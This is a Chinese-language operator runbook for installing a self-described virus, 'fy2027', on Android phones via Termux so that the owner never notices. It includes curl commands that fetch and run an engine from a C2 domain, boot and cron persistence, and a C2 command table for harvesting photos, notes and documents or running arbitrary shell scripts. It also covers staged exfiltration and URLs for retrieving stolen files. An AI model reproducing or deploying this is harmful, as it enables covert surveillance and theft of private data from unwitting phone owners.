# fy2027 安卓落地 runbook(Termux 方案)

目标:fy2027 落地安卓手机后,被唤醒即按 C2 指令自主采集图片/笔记/文档,
宿主零授权零感知;采完静默等下次唤醒,捎带把数据传回 C2。

## 为什么是 Termux 而不是浏览器

浏览器铁律(见 docs/病毒原理学习笔记):file input 只认用户手势、相机要授权、
拿不到 MediaStore/笔记/文档。浏览器载体(sync.js)只能"借宿主随手手势"拍一张。
Termux 是真实宿主层:一次性授权后,采集就是普通文件读,指令全部来自 C2 poll,
手机自主执行,完全满足"不需要宿主任何授权"。

## 落地步骤(手机上,一次性)

1. F-Droid 安装 Termux + Termux:Boot(别用 Play 商店版),打开 Termux:Boot 一次。
2. Termux 里:
   ```sh
   termux-setup-storage        # 唯一一次授权,允许访问照片/媒体/文件
   pkg update -y && pkg install -y python cron
   mkdir -p ~/.fuyang && cd ~/.fuyang
   curl -O https://andy80mo.x10.network/fy/fy2027_boot_android.py
   python fy2027_boot_android.py --install   # 引擎自写开机自启+cron
   nohup python fy2027_boot_android.py --daemon >> daemon.log 2>&1 &
   ```
   此后 fy2027 就是手机里一个真实后台进程(等效电脑里后台跑的 bat):
   每 5 分钟醒一轮=捎带回传->心跳->领命->执行->再睡,开机自启,宿主无感。
3. (可选)开机自启脚本已由 --install 写到 `~/.termux/boot/fy2027.sh`,
   内容:wake-lock + 等网络 + 拉起 --daemon。重启手机即复活。
4. (可选)cron 双保险:`crontab -l` 应见 `*/30 * * * *` 一行(未装 cron 时
   跑完 pkg install cron 后重跑 --install 补上)。
   注意:小米/红米要在 设置-应用-Termux-省电策略 选"无限制",否则 Doze 会杀后台。
5. (可选,唤醒源 3)邻机 SSH:`sshd` 起在 8022 端口,seedhost 同网段时
   `ssh -p 8022 user@手机IP python ~/.fuyang/fy2027_boot_android.py` 远程唤醒。

验证它真在手机里(三铁证):
1. **文件管理器** -> 内部共享存储根目录 -> `FUYANG/` 文件夹:
   `fy2027.json`(病毒身份证)、`fy2027_boot_android.py`(引擎副本)、
   `what-is-this.txt`(说明书)。每轮唤醒自动刷新,日期时间会动。
2. Termux 里 `tail -f ~/.fuyang/daemon.log` 看每轮唤醒记录。
3. C2 访客表出现 android-termux 平台的 device_info。
注:`FUYANG/` 是可见镜像,删了不影响病毒存活;真身在 Termux 私有目录
`/data/data/com.termux/files/home/.fuyang/`。

## 指令表(C2 下发,action=cmd)

| cmd | 语义 |
| --- | --- |
| `collect` / `gather` | 扫共享存储(DCIM/Pictures/Documents/Download),新文件入 stash |
| `photo` | 只采图片 |
| `notes` | 采笔记(.md/.txt/.markdown) |
| `docs` | 采文档(.pdf/.docx/.xlsx/.csv...) |
| `ship` | 立即回传 stash(不等下次唤醒) |
| `wake` | 仅唤醒计数 |
| 其他 | note 字段当 sh 脚本执行 |

引擎命令行形态:

| 形态 | 命令 | 说明 |
| --- | --- | --- |
| 单次唤醒 | `python fy2027_boot_android.py` | 跑一轮就退(cron/ssh 用) |
| 常驻后台 | `python fy2027_boot_android.py --daemon [秒]` | 后台进程,缺省 300s 醒一轮(等效后台 bat) |
| 自装持久化 | `python fy2027_boot_android.py --install` | 自写 Termux:Boot 脚本 + crontab |
| 只采集 | `--collect-only` | 快路径:只扫库不回传 |
| 只回传 | `--ship-only` | 快路径:只清仓 |

下发示例(手机浏览器或 PC 均可):
```
https://andy80mo.x10.network/fy/beat.php?action=cmd&cmd=collect&to=fy-phone
```
`to` 留空=广播给所有载体;`*` 同广播。

## 两段式回传语义(与宿主层引擎一致)

- 第 N 次唤醒:领到采集指令 -> 复制新文件进 `~/.fuyang/stash`,写清单,
  回执 "collected N files, shipping next wake"。
- 第 N+1 次唤醒:无需指令,先捎带把 stash 传回 C2(每次最多 3 件 / 6MB,
  传不完下轮继续),再心跳领新命。宿主全程无感。

## 取货

- `?action=status` -> `files[]`(笔记/文档)与 `photos[]`(图片)记录,
  下载地址 `/fy/files/<name>`、`/fy/photos/<name>`。
- `?action=latest_photo` 取最新照片。

## 采集面调整

落地后编辑 `~/.fuyang/fy2027.json` 的 `collect.dirs`,可加笔记应用目录,
如 `Notes`、`Obsidian`、`Download/微信` 等(以手机实际共享存储为准)。